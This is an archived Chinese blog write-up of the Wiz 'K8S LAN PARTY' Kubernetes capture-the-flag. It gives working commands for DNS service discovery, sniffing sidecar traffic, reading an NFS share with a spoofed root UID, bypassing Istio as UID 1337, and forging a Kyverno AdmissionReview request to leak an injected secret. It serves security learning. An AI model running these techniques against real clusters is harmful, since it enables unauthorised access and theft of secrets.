---
title: K8S LAN PARTY WriteUp
author: Z3n1th
blog_name: Z3n1th Blog
blog_url: https://z3n1th1.com/
source_url: https://z3n1th1.com/2025/06/k8s-lan-party-writeup
published_at: '2025-06-29'
archived_at: '2026-12-29'
category: 06-cloud-container
tags:
- Cloud
- EFS
- SideCar
- Kyverno
- Isito
summary: Z3n1th blog
license: 版权归原作者所有
content_hash: sha256:e77f4979246bd54325d36500c524de4e8e38d7721f236873dcf342c49f95d093
---

> **原文标题**：K8S LAN PARTY WriteUp
> **作者 / 博客**：Z3n1th（[Z3n1th Blog](https://z3n1th1.com/)）
> **原文链接**：<https://z3n1th1.com/2025/06/k8s-lan-party-writeup>
> **发布日期**：2025-06-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# K8S LAN PARTY

本文参考了 tari 师傅的[文章](https://tari.moe/2024/k8slanparty.html)

## RECON

```
DNSing with the stars

You have shell access to compromised a Kubernetes pod at the bottom of this page, and your next objective is to compromise other internal services further.

As a warmup, utilize DNS scanning to uncover hidden internal services and obtain the flag. We have "loaded your machine with dnscan to ease this process for further challenges.

All the flags in the challenge follow the same format: wiz_k8s_lan_party{*}
```

题目都提示了用 dnscan 去寻找 k8s 的主机, 那就是用 DNS 来探测服务, 然后这里可以用 K8S 的 ip 的域名 PTR,(DNS 指针记录, 提供与IP地址关联的域名)反解的特性来获取服务的服务名, 具体可以看这篇[文章](https://thegreycorner.com/2023/12/13/kubernetes-internal-service-discovery.html#kubernetes-dns-to-the-partial-rescue), 简单概括就是因为 Kubernetes DNS 服务会自动为集群中的 pod 和服务创建各种 DNS 记录, 在这题的环境中我们可以通过PTR反查域名

```bash
dig +short -x ip
dig +short SRV _https_.tcp.kubernetes.xxxxx
```

svc 的 ip 地址一般在 `apiserver` 所在的 b 段，查看 `apiserver ip`

```bash
player@wiz-k8s-lan-party:~$ env
KUBERNETES_SERVICE_PORT_HTTPS=443
KUBERNETES_SERVICE_PORT=443
USER_ID=7529c214-4ad3-44d1-89a6-ebc3d7fb4f57
HISTSIZE=2048
PWD=/home/player
HOME=/home/player
KUBERNETES_PORT_443_TCP=tcp://10.100.0.1:443
HISTFILE=/home/player/.bash_history
TMPDIR=/tmp
TERM=xterm-256color
SHLVL=1
KUBERNETES_PORT_443_TCP_PROTO=tcp
KUBERNETES_PORT_443_TCP_ADDR=10.100.0.1
KUBERNETES_SERVICE_HOST=10.100.0.1
KUBERNETES_PORT=tcp://10.100.0.1:443
KUBERNETES_PORT_443_TCP_PORT=443
HISTFILESIZE=2048
_=/usr/bin/env
```

然后有内置了dnscan, 那我们就直接扫一下b段

```bash
player@wiz-k8s-lan-party:~$ dnscan -subnet 10.100.0.1/16

player@wiz-k8s-lan-party:~$ curl getflag-service.k8s-lan-party.svc.cluster.local.
wiz_k8s_lan_party{between-thousands-of-ips-you-found-your-northen-star}
```

## FINDING NEIGHBOURS

```
Hello?

Sometimes, it seems we are the only ones around, but we should always be on guard against invisible sidecars reporting sensitive secrets.
```

他这里有提示 [sidecar](https://kubernetes.io/docs/concepts/workloads/pods/sidecar-containers/) 的文档,那我们就去查看一下,简要来说就是 Sidecar 是和主应用一起在同一个 Pod 运行的辅助容器,用于提供额外服务来增强/拓展主应用的功能,然后 sidecar 容器是在主应用程序容器之前启动并持续运行的容器(特殊的随着容器开启而启动的 `__Init__` 容器),它们可以独立于其他 `__Init__` 容器以及同一 Pod 中的主应用程序容器。这些容器可以启动、停止或重启，而不会影响主应用程序容器和其他 `__Init__` 容器,变更 Sidecar 的镜像不会导致 Pod 重启,但会触发容器重启,加上题目描述其实就能猜到是 Sidecar 的容器在不断的发数据

```bash
player@wiz-k8s-lan-party:~$ ifconfig
lo: flags=73<UP,LOOPBACK,RUNNING>  mtu 65536
        inet 127.0.0.1  netmask 255.0.0.0
        inet6 ::1  prefixlen 128  scopeid 0x10<host>
        loop  txqueuelen 1000  (Local Loopback)
        RX packets 0  bytes 0 (0.0 B)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 0  bytes 0 (0.0 B)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0

ns-c2a5f0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 192.168.18.5  netmask 255.255.255.254  broadcast 0.0.0.0
        inet6 fe80::9082:73ff:fe4e:2d7b  prefixlen 64  scopeid 0x20<link>
        ether 92:82:73:4e:2d:7b  txqueuelen 1000  (Ethernet)
        RX packets 167241  bytes 18213731 (18.2 MB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 182606  bytes 18105409 (18.1 MB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0

player@wiz-k8s-lan-party:~$ tcpdump -i ns-c2a5f0 -nn -vvv -XX
.......
07:41:35.156905 IP (tos 0x0, ttl 127, id 38115, offset 0, flags [DF], proto TCP (6), length 266)
    192.168.18.5.38524 > 10.100.171.123.80: Flags [P.], cksum 0x8989 (incorrect -> 0x5366), seq 1:215, ack 1, win 502, options [nop,nop,TS val 552392289 ecr 774259380], length 214: HTTP, length: 214
        POST / HTTP/1.1
        Host: reporting-service
        User-Agent: curl/7.64.0
        Accept: */*
        Content-Length: 63
        Content-Type: application/x-www-form-urlencoded

        wiz_k8s_lan_party{good-crime-comes-with-a-partner-in-a-sidecar}
```

![Pasted image 20250627154409.png](./images/01.webp)

## DATA LEAKAGE

```
Exposed File Share

The targeted big corp utilizes outdated, yet cloud-supported technology for data storage in production. But oh my, this technology was introduced in an era when access control was only network-based 🤦‍️.
```

看着题目信息 EFS 是 AWS 托管服务,然后能看到 flag 在根目录里面的 efs 文件夹但是没权限访问

```bash
player@wiz-k8s-lan-party:/$ ls
bin  boot  dev  efs  etc  home  lib  lib32  lib64  libx32  media  mnt  opt  proc  root  run  sbin  srv  sys  tmp  usr  var
player@wiz-k8s-lan-party:/$ cd efs/
player@wiz-k8s-lan-party:/efs$ ls -lah
total 8.0K
drwxr-xr-x 2 root   root   6.0K Mar 11  2024 .
drwxr-xr-x 1 player player   51 Jan  1 13:01 ..
---------- 1 daemon daemon   73 Mar 11  2024 flag.txt
```

既然是 EFS 我们可以先看一下当前主机挂载了什么

```bash
player@wiz-k8s-lan-party:/$ mount
......
fs-0779524599b7d5e7e.efs.us-west-1.amazonaws.com:/ on /efs type nfs4 (ro,relatime,vers=4.1,rsize=1048576,wsize=1048576,namlen=255,hard,noresvport,proto=tcp,timeo=600,retrans=2,sec=sys,clientaddr=192.168.23.121,local_lock=none,addr=192.168.124.98)
......
```

![Pasted image 20250627160939.png](./images/02.webp)

也符合上面题目说的一个过期的储存架构,这里能知道是使用 NFSv4,然后可以看 nfs-ls 的[文档](https://github.com/sahlberg/libnfs)知道默认使用 NFSv3,直接使用是没有权限查看的,但 nfs 存在一些配置问题如配置了 `no_root_squash` 客户端以 root 访问会映射为 nfs 服务端本地的 root 用户,那于是我们可以使用 `nfs-cat` 和 `nfs-ls` 的同时自设 `uid,gid,version` 实现越权读取

```bash
player@wiz-k8s-lan-party:~$ nfs-cat "nfs://fs-0779524599b7d5e7e.efs.us-west-1.amazonaws.com//flag.txt?version=4&uid=0&gid=0"
wiz_k8s_lan_party{old-school-network-file-shares-infiltrated-the-cloud!}
```

## BYPASSING BOUNDARIES

```
The Beauty and The Ist

Apparently, new service mesh technologies hold unique appeal for ultra-elite users (root users). Don't abuse this power; use it responsibly and with caution.
```

这题给了 policy

然后收集一下 `Istio svc`,先 dnscan 扫完能知道服务名为 `istio-protected-pod-service.k8s-lan-party.svc.cluster.local.`,然后这里直接请求是没有权限的因为会被 policy 禁止访问,然后这里看 tari 师傅的博客能知道 Istio 客户端存在一些绕过的方法:

1.UDP Protocol

2.1337 用户 UID,Istio 的 sidecar 创建基于 UID 的 iptables 规则,如果 Pod 中的主容器以 `UID 1337` 运行就能绕过使用 Envoy 代理 sidecar 的 iptables 规则,详情看这篇[文章]([ https://github.com/istio/istio/wiki/Understanding-IPTables-snapshot#use-pid-to-get-iptables])

3.当容器拥有 `CAP_SETUID` 权限时,任何具有该权限的进程都可以将 UID 更改为 1337

4.当容器被授予 `CAP_NET_ADMIN` 权限时，它可以重写自己的iptables规则并绕过Envoy代理

5.入站端口绕过

于是我们去找一下 UID 为 1337 的用户就行

```bash
root@wiz-k8s-lan-party:~# cat /etc/passwd | grep 1337
istio:x:1337:1337::/home/istio:/bin/sh

root@wiz-k8s-lan-party:~# su istio
$ id
uid=1337(istio) gid=1337(istio) groups=1337(istio)
$ curl istio-protected-pod-service.k8s-lan-party.svc.cluster.local.
wiz_k8s_lan_party{only-leet-hex0rs-can-play-both-k8s-and-linux}
```

## LATERAL MOVEMENT

```
Who will guard the guardians?

Where pods are being mutated by a foreign regime, one could abuse its bureaucracy and leak sensitive information from the administrative services.
```

我们先看一下它的 policy

`sensitive-ns` 命名空间部署了一个名为 `apply-flag-to-env` 的 `Kyverno` 策略,当有 Pod 创建请求发生时,K8s 动态准入控制(`Dynamic Admission Control`)会将该请求转发给 `Kyverno` 的 `Mutating Webhook`,由 `Kyverno` 根据策略动态注入 FLAG 环境变量,当前服务账户没有创建 Pod 的权限无法直接触发策略,但从我们可以尝试直接伪造 `AdmissionReview` 请求向 `Kyverno` 的 `Webhook` 地址发起请求模拟创建 Pod 的过程,从而间接触发策略逻辑并获取注入后的 FLAG 值。

然后我们先去搜集一下 svc

```bash
dnscan -subnet 10.100.0.1/16

10.100.86.210 -> kyverno-cleanup-controller.kyverno.svc.cluster.local.
10.100.126.98 -> kyverno-svc-metrics.kyverno.svc.cluster.local.
10.100.158.213 -> kyverno-reports-controller-metrics.kyverno.svc.cluster.local.
10.100.171.174 -> kyverno-background-controller-metrics.kyverno.svc.cluster.local.
10.100.217.223 -> kyverno-cleanup-controller-metrics.kyverno.svc.cluster.local.
10.100.232.19 -> kyverno-svc.kyverno.svc.cluster.local.
```

这里我们需要调用 `Kyverno` 的 mutate 接口(`AdmissionReview`),然后这里我们可以根据给的示例和 GPT 然后手搓一下,当然用 [kube-review](https://github.com/anderseknert/kube-review) 工具也可以

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: example-pod
  namespace: sensitive-ns
spec:
  containers:
    - name: example-container
      image: nginx
```

```bash
player@wiz-k8s-lan-party:~$ curl -k -X POST https://kyverno-svc.kyverno.svc.cluster.local/mutate -H "Content-Type: application/json" -d '{"apiVersion":"admission.k8s.io/v1","kind":"AdmissionReview","request":{"uid":"abcd1234-5678-90ab-cdef-111111111111","kind":{"group":"","version":"v1","kind":"Pod"},"resource":{"group":"","version":"v1","resource":"pods"},"requestKind":{"group":"","version":"v1","kind":"Pod"},"requestResource":{"group":"","version":"v1","resource":"pods"},"name":"example-pod","namespace":"sensitive-ns","operation":"CREATE","userInfo":{"username":"system:serviceaccount:sensitive-ns:default","uid":"eebdf9e3-28e5-46a5-8c26-111111111111","groups":["system:serviceaccounts","system:serviceaccounts:sensitive-ns","system:authenticated"]},"object":{"apiVersion":"v1","kind":"Pod","metadata":{"name":"example-pod","namespace":"sensitive-ns"},"spec":{"containers":[{"name":"example-container","image":"nginx"}]}},"oldObject":null,"options":{"apiVersion":"meta.k8s.io/v1","kind":"CreateOptions"},"dryRun":true}}'

//W3sib3AiOiJhZGQiLCJwYXRoIjoiL3NwZWMvY29udGFpbmVycy8wL2VudiIsInZhbHVlIjpbeyJuYW1lIjoiRkxBRyIsInZhbHVlIjoid2l6X2s4c19sYW5fcGFydHl7eW91LWFyZS1rOHMtbmV0LW1hc3Rlci13aXRoLWdyZWF0LXBvd2VyLXRvLW11dGF0ZS15b3VyLXdheS10by12aWN0b3J5fSJ9XX0sIHsicGF0aCI6Ii9tZXRhZGF0YS9hbm5vdGF0aW9ucyIsIm9wIjoiYWRkIiwidmFsdWUiOnsicG9saWNpZXMua3l2ZXJuby5pby9sYXN0LWFwcGxpZWQtcGF0Y2hlcyI6ImluamVjdC1lbnYtdmFycy5hcHBseS1mbGFnLXRvLWVudi5reXZlcm5vLmlvOiBhZGRlZCAvc3BlYy9jb250YWluZXJzLzAvZW52XG4ifX1d
```

![Pasted image 20250627174707.png](./images/03.webp)

里面的 patch 解 b64 后就有 flag 了

![Pasted image 20250627174756.png](./images/04.webp)

`wiz_k8s_lan_party{you-are-k8s-net-master-with-great-power-to-mutate-your-way-to-victory}`

![Pasted image 20250627174915.png](./images/05.webp)
